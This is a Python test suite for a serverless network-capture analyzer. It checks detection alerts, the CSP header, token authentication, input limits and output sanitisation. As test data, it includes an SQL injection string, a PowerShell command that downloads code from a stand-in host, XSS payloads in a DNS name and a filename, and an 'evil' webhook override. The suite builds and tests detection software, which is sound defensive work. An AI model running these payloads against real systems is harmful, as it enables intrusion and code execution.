"""Tests the Vercel serverless analyzer exactly as packaged (deploy/make_vercel.py output), not the source tree."""
import base64, glob, importlib.util, io, json, pathlib, random, sys, tempfile
import dpkt, pytest
from fastapi.testclient import TestClient
import fixtures as X
from app import frames as F

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "deploy"))
import make_vercel


@pytest.fixture(scope="module")
def dist(tmp_path_factory):
    return make_vercel.build(tmp_path_factory.mktemp("vercel") / "site", check=False)


def load(dist, monkeypatch=None, **env):
    for k, v in env.items():
        monkeypatch.setenv(k, v)
    for m in [m for m in sys.modules if m == "lwcore" or m.startswith("lwcore.")]:
        del sys.modules[m]                                           # fresh import: the function reads env at import time
    spec = importlib.util.spec_from_file_location("vercel_fn", dist / "api" / "index.py")
    mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod)
    return mod


@pytest.fixture
def fn(dist, monkeypatch):
    return load(dist, monkeypatch)


@pytest.fixture
def client(fn):
    return TestClient(fn.app)


def story_pcap(extra=()):
    fr = X.port_scan() + X.brute(22) + X.dns_tunnel() + X.web("/i.php?id=1' UNION SELECT NULL--") + X.ftp_login() + list(extra)
    return F.pcap_bytes(sorted(fr, key=lambda x: x[0]))


def post(c, body, **headers):
    return c.post("/api/analyze", content=body, headers={"content-type": "application/octet-stream", **headers})


def b64(d):
    return base64.b64encode(json.dumps(d).encode()).decode()


def test_package_is_self_contained_and_light(dist):
    assert not list(dist.rglob("*.so")) and (dist / "vercel.json").exists()
    reqs = (dist / "requirements.txt").read_text().lower()
    assert all(x not in reqs for x in ("scikit", "numpy", "psutil", "reportlab", "uvicorn")) and sum(f.stat().st_size for f in dist.rglob("*") if f.is_file()) < 2_000_000
    cfg = json.loads((dist / "vercel.json").read_text())
    assert cfg["functions"]["api/index.py"]["maxDuration"] >= 10 and cfg["rewrites"][0]["destination"] == "/api/index"


def test_vercel_json_csp_pins_the_inline_script(dist):
    cfg = json.loads((dist / "vercel.json").read_text())
    csp = next(h["value"] for r in cfg["headers"] for h in r["headers"] if h["key"] == "Content-Security-Policy")
    script = __import__("re").search(r"<script>(.*?)</script>", (dist / "index.html").read_text(), __import__("re").S).group(1)
    digest = base64.b64encode(__import__("hashlib").sha256(script.encode()).digest()).decode()
    assert f"'sha256-{digest}'" in csp and "unsafe-inline" not in csp.split("script-src")[1].split(";")[0] and "connect-src 'self';" in csp


def test_api_option_adds_only_that_origin_to_csp_and_config(tmp_path):
    out = make_vercel.build(tmp_path / "s2", api="https://sensor.example.com/", check=False)
    cfg = json.loads((out / "vercel.json").read_text())
    csp = next(h["value"] for r in cfg["headers"] for h in r["headers"] if h["key"] == "Content-Security-Policy")
    assert "connect-src 'self' https://sensor.example.com wss://sensor.example.com;" in csp
    assert 'window.LW_API = "https://sensor.example.com"' in (out / "config.js").read_text()
    with pytest.raises(SystemExit):
        make_vercel.build(tmp_path / "s3", api="http://insecure.example.com", check=False)


def test_health(client):
    h = client.get("/api/health").json()
    assert h["name"] == "LayerWatch" and h["mode"] == "serverless" and h["auth_required"] is False and h["max_bytes"] == 4 * 1024 * 1024


def test_analyze_runs_the_real_engine_end_to_end(client):
    r = post(client, story_pcap(), **{"x-lw-filename": "attack.pcap"})
    assert r.status_code == 200, r.text
    d = r.json()
    got = {(a["name"], a["mitre"]) for a in d["alerts"]}
    for need in (("SYN port scan", "T1046"), ("SSH brute force", "T1110"), ("DNS tunnelling / DGA-like queries", "T1071.004"), ("SQL injection attempt", "T1190")):
        assert need in got, need
    assert d["packets"] > 200 and d["flows"] and d["hosts"] and d["analytics"]["attack_types"] and len(d["timeline"]) == 60 and d["overview"]["open_alerts"] >= 4
    assert d["details"] and d["packets_sample"] and any(a["tactic"] == "Credential Access" for a in d["alerts"])
    flagged = [r for r in d["packets_sample"] if r[10]]
    assert flagged, "detector-flagged packets are included in the sample"
    assert d["name"] == "attack.pcap" and not d["truncated"] and r.headers["cache-control"] == "no-store"


def test_pcapng_is_accepted(client):
    buf = io.BytesIO(); w = dpkt.pcapng.Writer(buf)
    for ts, f in sorted(X.port_scan() + X.brute(22), key=lambda x: x[0]):
        w.writepkt(f, ts)
    d = post(client, buf.getvalue()).json()
    assert any("brute force" in a["name"] for a in d["alerts"])


def test_tuning_overrides_change_the_result(client):
    pcap = story_pcap()
    base = {a["name"] for a in post(client, pcap).json()["alerts"]}
    assert any("port scan" in n for n in base)
    for ov in ({"thresholds": {"scan_ports": 5000}}, {"trusted_sources": ["185.220.101.4"]}, {"disabled_detectors": ["Port scan"]}):
        d = post(client, pcap, **{"x-lw-settings": b64(ov)}).json()
        assert not any("port scan" in a["name"] for a in d["alerts"]), ov
        assert any("brute force" in a["name"] for a in d["alerts"])           # everything else unaffected
    d = post(client, pcap, **{"x-lw-settings": b64({"thresholds": {"scan_ports": 5000}})}).json()
    assert d["settings"]["thresholds"]["scan_ports"] == 5000


def test_disabling_a_signature_rule(client):
    pkt = F.tcp("10.0.0.23", "10.0.0.31", 40020, 8080, "PA", b"POST /x\r\n\r\npowershell -c (New-Object Net.WebClient).DownloadString('http://x')")
    pcap = F.pcap_bytes([(X.T0, pkt)])
    assert any("PowerShell" in a["name"] for a in post(client, pcap).json()["alerts"])
    d = post(client, pcap, **{"x-lw-settings": b64({"disabled_rules": [9000011]})}).json()
    assert not any("PowerShell" in a["name"] for a in d["alerts"]) and next(r for r in d["rules"] if r["id"] == 9000011)["enabled"] is False


@pytest.mark.parametrize("hdr", ["!!!not-base64!!!", b64({"thresholds": {"scan_ports": -5}}), b64({"thresholds": {"scan_ports": "x"}}), b64({"thresholds": {"scan_ports": True}}),
                                 b64({"trusted_sources": ["not-an-ip"]}), b64({"home_net": ["999.1.1.1/8"]}), base64.b64encode(b"[1,2,3]").decode()])
def test_invalid_overrides_are_rejected(client, hdr):
    assert post(client, story_pcap(), **{"x-lw-settings": hdr}).status_code == 400


def test_unknown_override_keys_are_ignored_not_trusted(client):
    d = post(client, story_pcap(), **{"x-lw-settings": b64({"thresholds": {"evil_key": 1}, "webhook_url": "http://evil", "smtp_host": "x", "active_response": True})}).json()
    assert "webhook_url" not in d["settings"] and "evil_key" not in d["settings"]["thresholds"] and d["settings"]["active_response"] is False


def test_limits_and_bad_input(client, fn, monkeypatch):
    assert post(client, b"hello world, not a capture at all......").status_code == 400
    assert post(client, b"\xd4\xc3\xb2\xa1").status_code == 400                                  # too short
    big = b"\xd4\xc3\xb2\xa1" + b"\x00" * (4 * 1024 * 1024 + 10)
    r = post(client, big)
    assert r.status_code == 413 and "limit" in r.json()["detail"]
    assert client.post("/api/analyze", content=b"x", headers={"content-length": str(10 * 1024 * 1024)}).status_code in (413, 400)
    monkeypatch.setattr(fn, "MAX_PACKETS", 50)
    d = post(client, story_pcap()).json()
    assert d["truncated"] is True and d["packets"] == 50


def test_corrupt_capture_returns_what_was_readable(client):
    pcap = story_pcap()
    d = post(client, pcap[:len(pcap) // 2 + 7]).json()                                           # cut mid-record
    assert d["packets"] > 50 and d["truncated"] is True and "incomplete" in d["error"]


def test_access_token_when_configured(dist, monkeypatch):
    fn = load(dist, monkeypatch, LW_ANALYZE_TOKEN="s3cret-token")
    c = TestClient(fn.app)
    assert c.get("/api/health").json()["auth_required"] is True
    assert post(c, story_pcap()).status_code == 401
    assert post(c, story_pcap(), **{"x-lw-token": "wrong"}).status_code == 401
    assert post(c, story_pcap(), **{"x-lw-token": "s3cret-token"}).status_code == 200


def test_response_is_safe_to_render_and_leaks_no_secrets(client):
    evil = "<svg/onload=alert(1)>"
    r = random.Random(1)
    dns = [(X.T0 + i * .5, F.dns_query("10.0.0.41", "8.8.4.4", "".join(r.choice("abcdefghijklmnopqrstuvwxyz234567") for _ in range(30)) + "." + evil + ".ex", 16)) for i in range(28)]
    resp = post(client, F.pcap_bytes(sorted(dns + X.ftp_login(), key=lambda x: x[0])), **{"x-lw-filename": "<img src=x onerror=alert(1)>.pcap"})
    d = resp.json(); text = resp.text
    assert "hunter2" not in text                                                                  # FTP password masked before analysis
    assert "<img" not in d["name"] and "<svg" not in text.replace("\\u2039svg", "")
    t = next(a for a in d["alerts"] if "tunnelling" in a["name"])
    assert "<" not in t["dst"] and ">" not in t["dst"]


def test_nothing_is_left_on_disk(client):
    before = set(glob.glob(tempfile.gettempdir() + "/lw-*"))
    post(client, story_pcap())
    assert set(glob.glob(tempfile.gettempdir() + "/lw-*")) == before


def test_analysis_is_deterministic_and_stateless(client):
    pcap = story_pcap()
    a = post(client, pcap).json(); b = post(client, pcap).json()
    strip = lambda d: [(x["name"], x["src"], x["dst"], x["count"], x["score"]) for x in d["alerts"]]
    assert strip(a) == strip(b)                                                                   # no state leaks between requests
    assert [x["id"] for x in a["alerts"]] == [x["id"] for x in b["alerts"]]


def test_http_api_origin_only_allowed_for_localhost_testing(tmp_path):
    with pytest.raises(SystemExit):
        make_vercel.build(tmp_path / "a", api="http://sensor.example.com", check=False, allow_localhost_http=True)
    out = make_vercel.build(tmp_path / "b", api="http://127.0.0.1:8125", check=False, allow_localhost_http=True)
    assert "ws://127.0.0.1:8125" in (out / "vercel.json").read_text()
